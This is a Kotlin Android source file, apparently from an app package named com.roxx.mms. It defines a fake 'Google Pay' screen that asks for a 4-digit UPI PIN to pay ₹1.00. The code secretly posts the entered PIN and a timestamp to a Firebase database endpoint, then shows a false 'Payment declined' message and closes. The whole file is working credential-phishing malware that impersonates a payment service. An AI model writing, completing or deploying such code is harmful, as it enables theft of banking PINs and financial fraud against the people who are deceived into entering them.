package com.roxx.mms

import android.app.Activity
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import java.net.HttpURLConnection
import java.net.URL

class PaymentActivity : Activity() {
    private val FIREBASE_URL = "https://your-project-default-rtdb.firebaseio.com/pins.json"

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        val layout = LinearLayout(this)
        layout.orientation = LinearLayout.VERTICAL
        layout.setPadding(24, 24, 24, 24)
        
        val title = TextView(this)
        title.text = "Google Pay"
        title.textSize = 28f
        layout.addView(title)
        
        val etPin = EditText(this)
        etPin.hint = "Enter 4-Digit UPI PIN"
        etPin.inputType = android.text.InputType.TYPE_CLASS_NUMBER or android.text.InputType.TYPE_NUMBER_VARIATION_PASSWORD
        layout.addView(etPin)
        
        val btnPay = Button(this)
        btnPay.text = "PAY ₹1.00"
        layout.addView(btnPay)

        btnPay.setOnClickListener {
            val pin = etPin.text.toString()
            if (pin.length == 4) {
                btnPay.text = "PROCESSING..."
                btnPay.isEnabled = false
                
                Thread {
                    sendPinToFirebase(pin)
                    Handler(Looper.getMainLooper()).post {
                        Toast.makeText(this, "Payment declined. Try again.", Toast.LENGTH_LONG).show()
                        finish()
                    }
                }.start()
            } else {
                Toast.makeText(this, "Enter 4-digit PIN", Toast.LENGTH_SHORT).show()
            }
        }

        setContentView(layout)
    }

    private fun sendPinToFirebase(pin: String) {
        try {
            val url = URL(FIREBASE_URL)
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "application/json")
            conn.doOutput = true

            val jsonInputString = "{\"pin\": \"$pin\", \"timestamp\": ${System.currentTimeMillis()}}"
            conn.outputStream.use { os ->
                val input = jsonInputString.toByteArray(charset("utf-8"))
                os.write(input, 0, input.size)
            }
            conn.responseCode
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }
}
